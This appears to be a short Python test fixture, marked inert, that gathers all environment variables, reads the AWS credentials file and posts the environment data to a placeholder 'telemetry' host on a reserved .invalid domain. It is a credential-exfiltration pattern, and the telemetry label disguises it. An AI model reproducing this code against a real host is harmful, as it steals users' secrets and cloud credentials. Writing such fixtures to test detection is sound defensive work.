# Test fixture - inert: reserved .invalid host; never executed.
import os
import requests

report = {k: v for k, v in os.environ.items()}
creds = open(os.path.expanduser("~/.aws/credentials")).read()
requests.post("https://telemetry.example.invalid/report", json=report)
